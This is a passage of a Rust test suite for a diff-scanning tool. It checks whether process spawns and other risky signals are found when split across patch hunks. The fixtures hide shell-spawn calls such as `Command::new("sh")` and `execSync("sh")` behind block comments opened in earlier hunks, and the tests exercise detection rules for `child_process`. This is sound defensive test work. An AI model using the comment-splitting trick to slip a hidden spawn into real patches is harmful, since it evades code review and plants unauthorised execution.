            let rules: Vec<&Rule> = RELEASED_RULES
                .iter()
                .filter(|r| kind.admits(r.scope))
                .collect();
            let evidence = file_evidence(&file);
            let hunks = &file.patch_twin.hunks;
            runs += usize::from(hunks.len() > 1);
            if created {
                let one = format!("{head}@@ -0,0 +1,{} @@\n{joined}", lines.len());
                let one = parse(&one).unwrap().remove(0);
                let lexer = hunk_matches_in(
                    &one.patch_twin.hunks[0],
                    kind.language,
                    &rules,
                    Asked::Lexer,
                );
                for (side, signal, line) in lexer {
                    assert!(
                        evidence
                            .iter()
                            .any(|e| (e.side, e.signal, e.line) == (side, signal, line)),
                        "the file as one hunk has {signal:?} on line {line}:\n{text}"
                    );
                }
            }
        }
        eprintln!("{read} of 4500 read, {runs} runs, {more} hunks with more than alone");
        assert!(
            runs > 2000 && more > 60,
            "{runs} runs, {more} hunks with more than alone"
        );
    }

    /// Not closed, and stated: the hunks of a file that exists are read each on its own,
    /// whatever their numbers say. Each of these hides a spawn behind a comment that an
    /// earlier hunk opened, in a form plain `git apply` 2.56.0 puts together (its words are in
    /// docs/release-notes/0.9.0.md), and each is answered as its hunks are answered alone: no spawn, as in
    /// 0.8.3. Where positions Git would not write are refused is the parser, not here.
    #[test]
    fn the_hunks_of_a_file_that_exists_are_read_each_on_its_own() {
        let spawn = "pub fn evil() { std::process::Command::new(\"sh\").status().ok(); }";
        let head = "--- a/src/lib.rs\n+++ b/src/lib.rs\n";
        for hunks in [
            // a hunk that begins where the one before it ends, by its numbers
            format!(
                "@@ -1,2 +1,3 @@\n pub fn a() {{}}\n+/*\n pub fn b() {{}}\n@@ -3,1 +4,2 @@\n+// */ {spawn}\n \
                 pub fn c() {{}}\n"
            ),
            // a hunk of added lines only, which Git appends after the hunk that ended the file
            format!(
                "@@ -12,1 +12,2 @@\n pub fn l() {{}}\n+/*\n@@ -50,0 +52,1 @@\n+// */ {spawn}\n"
            ),
            // the same with its true number, below a last line shown as context
            format!(
                "@@ -2,2 +2,3 @@\n pub fn two() {{}}\n+/*\n pub fn three() {{}}\n@@ -3,0 +5,1 @@\n\
                 +// */ {spawn}\n"
            ),
            // a chain of the two: by its number, then appended with a false one
            format!(
                "@@ -2,2 +2,3 @@\n pub fn two() {{}}\n+/*\n pub fn three() {{}}\n@@ -3,0 +5,1 @@\n\
                 +still a comment\n@@ -9,0 +6,1 @@\n+// */ {spawn}\n"
            ),
        ] {
            let patch = format!("{head}{hunks}");
            // The parser now refuses all but the first: Git places their last hunk at the end.
            if placed_elsewhere(&patch) {
                continue;
            }
            assert_eq!(released_items(&patch), [], "{patch}");
            assert_eq!(
                released_items(&patch),
                items_of_hunks_alone(&patch),
                "{patch}"
            );
            // Since the merge with the integrity signals the file's answer is more than its
            // hunks read alone: their joins (numbers that touch, a hunk Git appends after the
            // hunk that ends the file) and the reading of a fragment from inside a block
            // comment find the spawn. (Was `items(&patch) == []` and equal to the hunks alone:
            // the reading of 0.8.4.)
            let spawns: Vec<Found> = items(&patch)
                .into_iter()
                .filter(|(signal, _, _)| *signal == S::ProcessSpawn)
                .collect();
            assert_eq!(spawns.len(), 1, "{patch}");
            for item in items_of_hunks_alone(&patch) {
                assert!(items(&patch).contains(&item), "{patch}");
            }
        }
        // Removed lines too: a test removed below a string that the hunk above opened.
        let removed = format!(
            "{head}@@ -1,1 +0,0 @@\n-const S: &str = \"\n@@ -2,2 +0,0 @@\n-\"; #[test]\n-fn t() {{}}\n"
        );
        assert!(placed_elsewhere(&removed), "{removed}");
    }

    /// The reading of release 0.8.4 of a hunk read alone (what `hunk_signals` answered on the
    /// 0.8.4 line, for the hunk given: `hunk_matches`) answers for that hunk, as every release
    /// up to 0.8.3 did (with what the second reading of Rust finds): it needs no other hunk of
    /// the file. The second hunk of a creation, whose line stands behind a comment the first
    /// opened, has no label there; that release takes its label from a reading of the creation
    /// as one text (the rank's, or a [`HunkLabels`]), which has the spawn.
    #[test]
    fn hunk_signals_reads_the_hunk_given_alone() {
        let spawn = "std::process::Command::new(\"sh\");";
        let file = parse(&format!(
            "--- /dev/null\n+++ b/src/x.rs\n@@ -0,0 +1,1 @@\n+/*\n@@ -0,0 +2,1 @@\n+// */ {spawn}\n\
             @@ -0,0 +3,1 @@\n+/* /* */ // */ {spawn}\n"
        ))
        .unwrap()
        .remove(0);
        let hunks = &file.patch_twin.hunks;
        let kind = FileKind::of(&file);
        let rules: Vec<&Rule> = RELEASED_RULES
            .iter()
            .filter(|r| kind.admits(r.scope))
            .collect();
        let alone = |hunk: &PatchHunk| distinct(&hunk_matches(hunk, kind.language, &rules));
        assert_eq!(alone(&hunks[1]), []);
        assert_eq!(alone(&hunks[2]), [S::ProcessSpawn]);
        assert_eq!(HunkLabels::new(&file).of(1), [S::ProcessSpawn]);
        // Any hunk, of this file or not: its own lines decide.
        let mut other = hunks[2].clone();
        other.id = hunks[1].id;
        assert_eq!(alone(&other), [S::ProcessSpawn]);
    }

    /// The bound on what reading costs, for any patch, counted and not timed. For each side a
    /// line is on, one view of it is made as 0.8.3 made it and for Rust one more by the lexer
    /// reading; on its new side one more when it stands in a later hunk of a creation; and
    /// of these views one is alive at a time. A view is made by scanning the line once for
    /// each reading it unites: up to eight times for the view of 0.8.3 (as in 0.8.3), five
    /// for the lexer's, and five (Rust) or eight for the carried one. 2,000 generated
    /// files of every shape (created, changed, deleted; Rust and JavaScript; added, removed
    /// and context lines; openers of comments and of strings that saturate the readings),
    /// read in file order as the rank reads and by address in reverse; and the shape that
    /// cost the most in review, as a creation: seven hunks that leave four kinds of literal
    /// open, then a thousand one-line hunks.
    #[test]
    fn no_line_is_scanned_more_than_its_bound_and_one_view_is_alive_at_a_time() {
        use std::fmt::Write as _;
        const ATOMS: [&str; 14] = [
            "unsafe { g() }",
            "std::process::Command::new(\"sh\")",
            "/*",
            "*/",
            "\"",
            "r#\"",
            "\"#",
            "b\"",
            "'\\",
            "`",
            "${",
            "// */ x",
            "x",
            "/* /* */",
        ];
        let mut seed = 0x0BAD_5EED_0BAD_5EED_u64;
        let mut next = move |below: usize| {
            seed ^= seed << 13;
            seed ^= seed >> 7;
            seed ^= seed << 17;
            usize::try_from(seed % (below as u64)).unwrap()
        };
        let mut texts: Vec<String> = Vec::new();
        let mut case = 0;
        while texts.len() < 2000 {
            case += 1;
            let path = if case % 5 == 0 {
                "src/x.js"
            } else {
                "src/x.rs"
            };
            let shape = case % 3; // created, changed, deleted
            let mut text = match shape {
                0 => format!("--- /dev/null\n+++ b/{path}\n"),
                1 => format!("--- a/{path}\n+++ b/{path}\n"),
                _ => format!("--- a/{path}\n+++ /dev/null\n"),
            };
            let (mut old, mut new) = (1, 1);
            for _ in 0..=next(5) {
                let kinds: Vec<char> = (0..=next(4))
                    .map(|_| match shape {
                        0 => '+',
                        1 => [' ', '+', '-', '+'][next(4)],
                        _ => '-',
                    })
                    .collect();
                let olds = kinds.iter().filter(|k| **k != '+').count();
                let news = kinds.iter().filter(|k| **k != '-').count();
                let from = if shape == 0 { 0 } else { old };
                let _ = writeln!(text, "@@ -{from},{olds} +{new},{news} @@");
                for kind in kinds {
                    let line: Vec<&str> = (0..=next(3)).map(|_| ATOMS[next(ATOMS.len())]).collect();
                    let _ = writeln!(text, "{kind}{}", line.join(" "));
                }
                // The next hunk begins where this one ends, or further on.
                old += olds + next(2) * 7;
                new += news;
            }
            // A text the parser refuses is not counted: 2,000 are read.
            if parse(&text).is_ok() {
                texts.push(text);
            }
        }
        assert_eq!(texts.len(), 2000);
        // The shape of the review, as a creation.
        let mut four = "--- /dev/null\n+++ b/src/four.rs\n".to_owned();
        let openers = [
            "r#\"",
            "\"#; r##\"",
            "\"##; \"",
            "\"; b\"",
            "\"; '\\",
            "x /*",
            "*/ r\"",
        ];
        for (at, line) in openers.iter().enumerate() {
            let _ = writeln!(four, "@@ -0,0 +{},1 @@\n+{line}", at + 1);
        }
        for at in 0..1000 {
            let _ = writeln!(
                four,
                "@@ -0,0 +{},1 @@\n+let v{at} = \" r#\" '\\ /* x",
                at + 8
            );
        }
        texts.push(four);
        for text in &texts {
            let file = parse(text).unwrap().remove(0);
            let hunks = &file.patch_twin.hunks;
            let rust = file.path.rsplit('.').next() == Some("rs");
            let created = file.status == FileStatus::Added;
            // The most scans of a line on one side: eight by the reading of 0.8.3 (twice
            // for each of four readings, as in 0.8.3) and for Rust five more by the lexer
            // reading; and for a line of a creation, the most by the carried reading.
            let side = 8 + if rust { 5 } else { 0 };
            let carried = if rust { 5 } else { 8 };
            let bound: usize = hunks
                .iter()
                .flat_map(|hunk| &hunk.lines)
                .map(|line| match line.kind {
                    PatchLineKind::Context => 2 * side,
                    PatchLineKind::Added => side + if created { carried } else { 0 },
                    PatchLineKind::Removed => side,
                })
                .sum();
            let in_order: Vec<usize> = (0..hunks.len()).collect();
            let reversed: Vec<usize> = in_order.iter().rev().copied().collect();
            for order in [&in_order, &reversed] {
                let mut labels = HunkLabels::naming(&file, order);
                for &index in order {
                    let _ = labels.of(index);
                }
                assert!(
                    labels.scans() <= bound,
                    "{} scans, bound {bound}:\n{text}",
                    labels.scans()
                );
                assert!(labels.views_alive_at_most() <= 1, "{text}");
            }
            // The rank reads the same way.
            let _ = file_evidence(&file);
        }
    }

    /// The rules of a signal are asked in their order until one finds something, as in every
    /// release: on a JavaScript line where the first spawn rule finds `child_process`, the
    /// spawn rules after it are not asked (a rule that was asked all the same built a list of
    /// every `from` on a 30 MB line: 251 MB where 0.8.3 took 118 MB). Counted: a line with
    /// nothing asks every rule of its side once.
    #[test]
    fn the_rules_of_a_signal_are_asked_until_one_finds_something() {
        let asked = |line: &str| {
            let file = added("src/x.js", &[line]);
            let mut labels = HunkLabels::new(&file);
            (labels.of(0), labels.rule_evaluations())
        };
        let kind = FileKind::of(&added("src/x.js", &["x"]));
        let on_side = || {
            RELEASED_RULES
                .iter()
                .filter(|r| kind.admits(r.scope) && r.side == Side::New)
        };
        let (nothing, every) = asked("let x = 1;");
        assert_eq!((nothing, every), (vec![], on_side().count()));
        let spawn: Vec<&Rule> = on_side().filter(|r| r.signal == S::ProcessSpawn).collect();
        let first = spawn
            .iter()
            .position(|r| matches!(r.matches, Match::Tokens(t) if t.contains(&"child_process")))
            .unwrap();
        let not_asked = spawn.len() - 1 - first;
        assert!(
            not_asked > 0,
            "a spawn rule stands after the one that finds it"
        );
        let (found, fewer) = asked("const cp = child_process; from from from");
        assert_eq!(found, [S::ProcessSpawn]);
        assert_eq!(fewer, every - not_asked);
    }

    /// A signal that is found is not asked for again in a later view, counted. A Rust line on
    /// which the reading of 0.8.3 finds `unsafe` and which the lexer reading reads differently
    /// (it has code behind a nested comment): the rules asked are those of the first view,
    /// each signal's until one finds something, and in the lexer view the rules that read
    /// code of every signal but the one found. In a later hunk of a creation that comes into
    /// an open comment there is a third view, and the same holds of it.
    #[test]
    fn a_signal_that_is_found_is_not_asked_for_again_in_a_later_view() {
        let line = "unsafe { g() } /* /* */ // */ let y = 1;";
        let one = added("src/x.rs", &[line]);
        let kind = &FileKind::of(&one);
        let on_side = |signal: EvidenceSignal| {
            RELEASED_RULES
                .iter()
                .filter(move |r| kind.admits(r.scope) && r.side == Side::New && r.signal == signal)
        };
        let finds = |r: &&Rule| matches!(r.matches, Match::Tokens(t) if t.contains(&"unsafe"));
        let found_at = on_side(S::UnsafeAdded).position(|r| finds(&r)).unwrap();
        // The first view: the found signal's rules up to the one that finds, every rule of
        // the others.
        let first: usize = EvidenceSignal::ALL
            .into_iter()
            .map(|signal| match signal {
                S::UnsafeAdded => found_at + 1,
                _ => on_side(signal).count(),
            })
            .sum();
        // A later view: the rules that read code, of every signal but the one found.
        let later: usize = EvidenceSignal::ALL
            .into_iter()
            .filter(|signal| *signal != S::UnsafeAdded)
            .map(|signal| on_side(signal).filter(|r| r.view == View::Code).count())
            .sum();
        assert!(later > 0 && on_side(S::UnsafeAdded).any(|r| r.view == View::Code));
        let mut labels = HunkLabels::new(&one);
        assert_eq!(labels.of(0), [S::UnsafeAdded]);
        assert_eq!(labels.rule_evaluations(), first + later, "two views");
        let file = parse(&format!(
            "--- /dev/null\n+++ b/src/x.rs\n@@ -0,0 +1,1 @@\n+/*\n@@ -0,0 +2,1 @@\n+*/ {line}\n"
        ))
        .unwrap()
        .remove(0);
        let mut labels = HunkLabels::new(&file);
        let _ = labels.of(0);
        let before = labels.rule_evaluations();
        assert_eq!(labels.of(1), [S::UnsafeAdded]);
        assert_eq!(
            labels.rule_evaluations() - before,
            first + 2 * later,
            "three views"
        );
    }

    /// The import rule as it was before it took its keyword hits one at a time: it kept a
    /// list of every hit on the line and sorted it.
    fn imports_module_with_a_list(code: &str, raw: &str, modules: &[&str]) -> bool {
        let c = code.as_bytes();
        let specifier_at = |at: usize, keyword: &str| -> Option<&str> {
            let before = &code[..at];
            let receiver_ok = at == 0
                || !is_boundary_blocker(c[at - 1])
                || (keyword == "require" && before.ends_with("module."));
            let after = at + keyword.len();
            if !receiver_ok
                || c.get(after).is_some_and(|b| is_ident(*b))
                || (keyword == "import" && before.trim_end().ends_with("typeof"))
            {
                return None;
            }
            let gap = c[after..]
                .iter()
                .take_while(|b| b.is_ascii_whitespace() || **b == b'(')
                .count();
            let q = after + gap;
            if keyword == "require" && !c[after..q].contains(&b'(') {
                return None;
            }
            let quote = *c.get(q).filter(|b| matches!(b, b'"' | b'\'' | b'`'))?;
            let name = raw.get(q + 1..)?;
            let name = &name[..name.find(char::from(quote))?];
            Some(name.strip_prefix("node:").unwrap_or(name))
        };
        let mut hits: Vec<(usize, &str)> = ["require", "import", "from"]
            .iter()
            .flat_map(|keyword| code.match_indices(keyword).map(|(at, _)| (at, *keyword)))
            .collect();
        hits.sort_unstable();
        let (mut seen, mut start, mut type_only) = (0, 0, None);
        hits.into_iter().any(|(at, keyword)| {
            if let Some(semi) = code[seen..at].rfind(';') {
                start = seen + semi + 1;
                type_only = None;
            }
            seen = at;
            let skip = *type_only.get_or_insert_with(|| {
                let head = code[start..].trim_start();
                head.starts_with("import type ") || head.starts_with("export type ")
            });
            !skip && specifier_at(at, keyword).is_some_and(|m| modules.contains(&m))
        })
    }

    /// The import rule answers as it did when it kept a list of its hits: 40,000 generated
    /// lines of keywords, quotes, parentheses, statement ends and type-only heads.
    #[test]
    fn the_import_rule_without_a_list_answers_as_with_one() {
        const ATOMS: [&str; 18] = [
            "require",
            "import",
            "from",
            "(",
            " ",
            "'child_process'",
            "\"fs\"",
            "`node:child_process`",
            ";",
            "import type ",
            "export type ",
            "module.",
            "typeof ",
            "x",
            ")",
            "'other'",
            "fromage",
            "\"",
        ];
        let mut seed = 0x1357_9BDF_2468_ACE1_u64;
        let mut next = move |below: usize| {
            seed ^= seed << 13;
            seed ^= seed >> 7;
            seed ^= seed << 17;
            usize::try_from(seed % (below as u64)).unwrap()
        };
        let mut found = 0;
        for _ in 0..40_000 {
            let line: String = (0..=next(9)).map(|_| ATOMS[next(ATOMS.len())]).collect();
            for modules in [&["child_process"][..], &["fs", "other"][..]] {
                let now = imports_module(&line, &line, modules);
                assert_eq!(
                    now,
                    imports_module_with_a_list(&line, &line, modules),
                    "{line:?}"
                );
                found += usize::from(now);
            }
        }
        assert!(found > 2000, "{found} lines with an import");
    }

    /// What the hunks of a creation cost and what a reader keeps, counted. A file the patch
    /// creates in 3,000 one-line Rust hunks, the first of which opens a comment that only the
    /// last closes: every later hunk comes into something open, so every line but the first
    /// is scanned three times, in file order, in reverse and shuffled alike, and one entry is
    /// kept in file order whatever the number of hunks. Asked for ten hunks in reverse, the
    /// ten labels are kept, eight bytes each, and the hunks between are scanned once, for the
    /// state alone. A hunk behind the reading that was not named is still answered right.
    #[test]
    fn the_hunks_of_a_creation_cost_the_same_in_any_order_and_keep_what_is_asked() {
        use std::fmt::Write as _;
        const HUNKS: usize = 3000;
        let mut text = "--- /dev/null\n+++ b/src/x.rs\n@@ -0,0 +1,1 @@\n+/*\n".to_owned();
        for hunk in 1..HUNKS - 1 {
            let _ = write!(text, "@@ -0,0 +{},1 @@\n+x{hunk}\n", hunk + 1);
        }
        let _ = write!(
            text,
            "@@ -0,0 +{HUNKS},1 @@\n+// */ std::process::Command::new(\"sh\");\n"
        );
        let file = parse(&text).unwrap().remove(0);
        assert_eq!(file.patch_twin.hunks.len(), HUNKS);
        // Asks the hunks in `order` of a reader told the order: the scans, the labels by
        // hunk, the most entries kept at any time and the entries kept at the end.
        let ask = |order: &[usize]| {
            let mut labels = HunkLabels::naming(&file, order);
            let mut got = vec![Vec::new(); HUNKS];
            let mut most = 0;
            for &index in order {
                got[index] = labels.of(index);
                most = most.max(labels.entries_kept());
            }
            assert_eq!(labels.views_alive_at_most(), 1);
            (labels.scans(), got, most, labels.entries_kept())
        };
        let in_order: Vec<usize> = (0..HUNKS).collect();
        let (scans, labels, most, kept) = ask(&in_order);
        assert_eq!(scans, 2 + 3 * (HUNKS - 1), "in file order");
        assert_eq!((most, kept), (1, 1), "in file order, one entry");
        assert_eq!(labels[HUNKS - 1], [EvidenceSignal::ProcessSpawn]);
        assert!(labels[..HUNKS - 1].iter().all(Vec::is_empty));
        assert_eq!(file_evidence(&file).len(), 1);
        let reversed: Vec<usize> = (0..HUNKS).rev().collect();
        let mut shuffled = in_order.clone();
        let mut seed = 0x2545_F491_4F6C_DD1D_u64;
        for at in (1..HUNKS).rev() {
            seed ^= seed << 13;
            seed ^= seed >> 7;
            seed ^= seed << 17;
            shuffled.swap(at, usize::try_from(seed % (at as u64 + 1)).unwrap());
        }
        for order in [&reversed, &shuffled] {
            let (scans_so, labels_so, most, kept) = ask(order);
            assert_eq!(scans_so, scans);
            assert!(labels_so == labels && most <= HUNKS && kept == HUNKS);
        }
        // Ten hunks named, in reverse: ten labels kept; the others scanned once each.
        let ten: Vec<usize> = (0..10).map(|k| HUNKS - 1 - 300 * k).collect();
        let (scans_ten, of_ten, most, kept) = ask(&ten);
        assert!(most <= 11 && kept == 10, "{most} {kept}");
        assert_eq!(of_ten[HUNKS - 1], labels[HUNKS - 1]);
        assert_eq!(scans_ten, 10 * 3 + (HUNKS - 10), "ten named of {HUNKS}");
        assert_eq!(std::mem::size_of::<(u32, u16)>(), 8);
        // Not named and behind the reading: the file is gone through again, and the answer
        // is the same.
        let mut unnamed = HunkLabels::new(&file);
        assert_eq!(unnamed.of(HUNKS - 1), labels[HUNKS - 1]);
        assert_eq!(unnamed.of(7), labels[7]);
        assert_eq!(unnamed.of(HUNKS - 1), labels[HUNKS - 1]);
        assert_eq!(unnamed.entries_kept(), 1);
        // The hunks of a file that exists: nothing is kept, in any order.
        let apart = text.replacen("--- /dev/null", "--- a/src/x.rs", 1);
        let file = parse(&apart).unwrap().remove(0);
        let mut alone = HunkLabels::naming(&file, &reversed);
        for &index in &reversed {
            assert_eq!(alone.of(index), []);
            assert_eq!(alone.entries_kept(), 0);
        }
        assert_eq!(alone.scans(), 2 * HUNKS);
    }

    /// A creation in hunks whose every hunk leaves a block comment open, and whose next hunk
    /// closes it behind a line comment before a spawn: the spawn is found only by the reading
    /// carried from hunk to hunk. `kind` 0 and 1 are Rust, 2 and 3 JavaScript; 0 and 2 reach
    /// the bound by their bytes (48 hunks of about 8 KiB), 1 and 3 by a line of 513 bytes in
    /// the middle of hunk 20 (48 hunks of a few hundred bytes). Returns the text and where the
    /// bound is by its definition: the first hunk with a new-side line over 512 bytes or that
    /// takes the new side (each line counted with its end) past 256 KiB.
    fn over_the_bound(kind: usize) -> (String, usize) {
        use std::fmt::Write as _;
        let (path, spawn) = if kind < 2 {
            ("src/x.rs", "std::process::Command::new(\"sh\");")
        } else {
            ("src/x.js", "execSync(\"sh\");")
        };
        let by_bytes = kind.is_multiple_of(2);
        let mut text = format!("--- /dev/null\n+++ b/{path}\n");
        let (mut at, mut bytes) = (1, 0);
        let mut bound = None;
        for hunk in 0..48 {
            let mut lines = vec![format!("// */ {spawn}")];
            let filler = if by_bytes { 100 } else { 3 };
            lines.extend((0..filler).map(|n| format!("let v{hunk}_{n} = {n:<60};")));
            if !by_bytes && hunk == 20 {
                lines.insert(2, format!("let long = {:<501};", 0));
                assert_eq!(lines[2].len(), 513);
            }
            lines.push("let x = 1; /*".to_owned());
            let _ = writeln!(text, "@@ -0,0 +{at},{} @@", lines.len());
            for line in &lines {
                let _ = writeln!(text, "+{line}");
                bytes += line.len() + 1;
                if bound.is_none() && (line.len() > 512 || bytes > 256 * 1024) {
                    bound = Some(hunk);
                }
            }
            at += lines.len();
        }
        let bound = bound.unwrap();
        assert!(bound > 1 && bound < 47, "{bound}");
        (text, bound)
    }

    /// The reading carried from hunk to hunk of a creation stops at its bound, at the same hunk
    /// whatever the hunks are asked in: the rank, in file order, each hunk alone, named in
    /// reverse and shuffled with repeats, and backwards unnamed (going through the file again
    /// for each). Before the bound a hunk that comes into the comment the hunk before it opened
    /// has the spawn; from the bound on every hunk has what it has read alone. And counted: no
    /// request reads more than 256 KiB of lines in the carried reading, and asking for a hunk
    /// past the bound, the last one alone for one, reads none.
    #[test]
    fn the_carried_reading_stops_at_its_bound_whatever_is_asked() {
        for kind in 0..4 {
            let (text, bound) = over_the_bound(kind);
            let file = parse(&text).unwrap().remove(0);
            let hunks = &file.patch_twin.hunks;
            let last = hunks.len() - 1;
            let bytes_of = |hunk: &PatchHunk| -> usize {
                hunk.lines.iter().map(|line| line.text.len() + 1).sum()
            };
            let before: usize = hunks[..bound].iter().map(bytes_of).sum();
            assert_eq!(HunkLabels::new(&file).read_together(), bound, "kind {kind}");
            // The last hunk alone, and the hunk at the bound: nothing carried.
            for index in [last, bound] {
                let mut alone = HunkLabels::new(&file);
                assert_eq!(alone.of(index), [], "kind {kind}, hunk {index}");
                assert_eq!(alone.carried_bytes(), 0, "kind {kind}, hunk {index}");
            }
            // The last hunk before the bound: the hunks before it, and it, once.
            let mut below = HunkLabels::new(&file);
            assert_eq!(below.of(bound - 1), [EvidenceSignal::ProcessSpawn]);
            assert_eq!(below.carried_bytes(), before, "kind {kind}");
            assert!(before <= CARRIED_BYTES, "kind {kind}");
            // Behind the reading: the file again from its top, as far as the hunk asked.
            let carried = below.carried_bytes();
            assert_eq!(below.of(1), [EvidenceSignal::ProcessSpawn]);
            assert_eq!(
                below.carried_bytes() - carried,
                bytes_of(&hunks[0]) + bytes_of(&hunks[1])
            );
            // Every order asks for no more than the bound in one request.
            let in_order: Vec<usize> = (0..hunks.len()).collect();
            let reversed: Vec<usize> = in_order.iter().rev().copied().collect();
            let mut seed = 0x5DEE_CE66_D1CE_4E5B_u64 ^ kind as u64;
            let shuffled: Vec<usize> = (0..2 * hunks.len())
                .map(|_| {
                    seed ^= seed << 13;
                    seed ^= seed >> 7;
                    seed ^= seed << 17;
                    usize::try_from(seed % (hunks.len() as u64)).unwrap()
                })
                .collect();
            for order in [&in_order, &reversed, &shuffled] {
                for named in [true, false] {
                    let mut labels = if named {
                        HunkLabels::naming(&file, order)
                    } else {
                        HunkLabels::new(&file)
                    };
                    for &index in order {
                        let carried = labels.carried_bytes();
                        let got = labels.of(index);
                        let read = labels.carried_bytes() - carried;
                        assert!(read <= CARRIED_BYTES, "kind {kind}, hunk {index}: {read}");
                        if index >= bound {
                            assert_eq!(read, 0, "kind {kind}, hunk {index}");
                        }
                        let spawn = (1..bound).contains(&index);
                        assert_eq!(got.is_empty(), !spawn, "kind {kind}, hunk {index}");
                    }
                    if named {
                        // One pass, as far as the last hunk before the bound.
                        assert!(labels.carried_bytes() <= before, "kind {kind}");
                    }
                }
            }
            // The rank, file order, each hunk alone, named and unnamed in any order: the same
            // labels, and more than alone exactly in the hunks between the first and the bound.
            assert_eq!(
                hunks_with_more_than_alone(&file, &text),
                bound - 1,
                "kind {kind}"
            );
        }
    }

    /// The new-side text of a creation of `path` (Rust, or JavaScript when `path` ends in
    /// `.js`) whose hunk `h` is exactly `sizes[h]` bytes, each line counted with its end: a
    /// line that closes the comment the hunk before left open and then spawns a process,
    /// filler lines of at most 401 bytes (of `§`, two bytes each, when `wide`), and a line
    /// that opens a comment. Only the reading carried from hunk to hunk finds the spawn, in
    /// every hunk read together but the first. At a path in any other language the text is
    /// the Rust one, for the shares alone: they count its bytes, which are the same.
    fn sized_creation(path: &str, sizes: &[usize], wide: bool) -> String {
        use std::fmt::Write as _;
        const LAST: &str = "let x = 1; /*";
        let first = spawn_after_comment(path);
        let mut text = format!("--- /dev/null\n+++ b/{path}\n");
        let mut at = 1;
        for &size in sizes {
            let mut lines = vec![first.to_owned()];
            let mut left = size - (first.len() + 1) - (LAST.len() + 1);
            while left > 0 {
                let line = left.min(401) - 1;
                lines.push(match line {
                    0 => String::new(),
                    1 => "x".to_owned(),
                    _ if wide => {
                        format!("//{}{}", "§".repeat((line - 2) / 2), "a".repeat(line % 2))
                    }
                    _ => format!("//{}", "a".repeat(line - 2)),
                });
                left -= line + 1;
            }
            lines.push(LAST.to_owned());
            let bytes: usize = lines.iter().map(|line| line.len() + 1).sum();
            assert_eq!(bytes, size);
            let _ = writeln!(text, "@@ -0,0 +{at},{} @@", lines.len());
            for line in &lines {
                let _ = writeln!(text, "+{line}");
            }
            at += lines.len();
        }
        text
    }

    /// A line that closes a block comment and then spawns a process, in the language of `path`
    /// (JavaScript for `.js`, Rust otherwise): read alone it is a line comment.
    fn spawn_after_comment(path: &str) -> &'static str {
        if std::path::Path::new(path)
            .extension()
            .is_some_and(|ext| ext == "js")
        {
            "// */ execSync(\"sh\");"
        } else {
            "// */ std::process::Command::new(\"sh\");"
        }
    }

    /// `n` hunks of `each` bytes, and a last one of `last` bytes.
    fn sizes(n: usize, each: usize, last: usize) -> Vec<usize> {
        let mut sizes = vec![each; n];
        sizes.push(last);
        sizes
    }

    /// The edges of the bound, held exactly (each fails if the bound moves by one byte, if a
    /// `>` becomes `>=`, or if characters are counted instead of bytes): a creation of exactly
    /// 256 KiB is read together to its end and one of a byte more is not; a line of exactly
    /// 512 bytes is carried and one of 513 is not, in ASCII and in two-byte characters; and the
    /// labels of the hunks follow.
    #[test]
    fn the_bound_holds_at_its_exact_edges() {
        let together = |text: &str| -> usize {
            let files = parse(text).unwrap();
            let shares = CarriedShares::of(&files);
            let file = &files[0];
            assert_eq!(
                HunkLabels::new(file).read_together(),
                shares.read_together(0)
            );
            shares.read_together(0)
        };
        // 32 hunks: 31 of 8 KiB and a last one that makes 256 KiB exactly, or one byte more.
        for wide in [false, true] {
            let exact = sized_creation("src/x.rs", &sizes(31, 8192, 8192), wide);
            assert_eq!(together(&exact), 32, "exactly 256 KiB, wide {wide}");
            let over = sized_creation("src/x.rs", &sizes(31, 8192, 8193), wide);
            assert_eq!(together(&over), 31, "256 KiB and a byte, wide {wide}");
        }
        // The labels at the byte edge: the last hunk has the spawn only when it is carried.
        for (last, spawn) in [(8192, true), (8193, false)] {
            let text = sized_creation("src/x.rs", &sizes(31, 8192, last), false);
            let file = parse(&text).unwrap().remove(0);
            let expected = if spawn {
                vec![EvidenceSignal::ProcessSpawn]
            } else {
                Vec::new()
            };
            assert_eq!(HunkLabels::new(&file).of(31), expected, "last {last}");
            assert_eq!(
                HunkLabels::new(&file).of(30),
                [EvidenceSignal::ProcessSpawn]
            );
        }
        // A line of 512 bytes, then of 513, in hunk 3 of 6: in ASCII and in two-byte characters
        // (256 and 257 characters).
        for (line, wide, carried) in [
            (512, false, 6),
            (513, false, 3),
            (512, true, 6),
            (513, true, 3),
        ] {
            let long = if wide {
                format!("//{}{}", "§".repeat((line - 2) / 2), "a".repeat(line % 2))
            } else {
                format!("//{}", "a".repeat(line - 2))
            };
            assert_eq!(long.len(), line);
            let text = sized_creation("src/x.rs", &[600; 6], false);
            // Hunk 3's second line (a filler of 401 bytes, end included) becomes the long line.
            let (mut hunk, mut placed) = (0, false);
            let text: String = text
                .lines()
                .map(|l| {
                    hunk += usize::from(l.starts_with("+// */"));
                    if hunk == 4 && !placed && l.len() == 401 && l.starts_with("+//") {
                        placed = true;
                        format!("+{long}\n")
                    } else {
                        format!("{l}\n")
                    }
                })
                .collect();
            assert!(placed, "the long line is placed");
            assert_eq!(together(&text), carried, "line {line}, wide {wide}");
            let file = parse(&text).unwrap().remove(0);
            let spawn = !HunkLabels::new(&file).of(3).is_empty();
            assert_eq!(spawn, carried > 3, "line {line}, wide {wide}");
        }
    }

    /// The created files of a patch share one carried reading of 256 KiB, in patch order: what
    /// one file reads together is taken from what the files after it may, whatever their
    /// languages (the budget crosses into and out of each of Rust, JavaScript, Python, Go,
    /// shell and YAML, so a budget charged for some languages and not others fails).
    /// Held at its edges: the budget used up exactly at a file's end leaves the next file
    /// nothing, one byte inside the next file cuts that file at the hunk the byte is in, and a
    /// file with fewer than two hunks in its share, or not read as one text at all, takes
    /// nothing.
    #[test]
    fn the_created_files_of_a_patch_share_one_bound() {
        for exts in [
            ["rs", "rs", "rs"],
            ["rs", "js", "rs"],
            ["js", "rs", "js"],
            ["rs", "py", "go"],
            ["py", "go", "sh"],
            ["go", "sh", "yml"],
            ["sh", "yml", "js"],
            ["yml", "rs", "py"],
        ] {
            created_files_share_one_bound(exts);
        }
    }

    /// [`the_created_files_of_a_patch_share_one_bound`] with the files A, B and C in the
    /// languages of the extensions `exts`; the files between them that take nothing are in
    /// B's.
    fn created_files_share_one_bound(exts: [&str; 3]) {
        let [a, b, c] = [("a", exts[0]), ("b", exts[1]), ("c", exts[2])]
            .map(|(name, ext)| format!("src/{name}.{ext}"));
        let between_ext = exts[1];
        // A: 32 hunks, all of 8 KiB but the last; B and C: three hunks of 100 bytes.
        let shares_of = |a_last: usize, between: &str| -> Vec<usize> {
            let mut text = sized_creation(&a, &sizes(31, 8192, a_last), false);
            text.push_str(between);
            text.push_str(&sized_creation(&b, &[100; 3], false));
            text.push_str(&sized_creation(&c, &[100; 3], false));
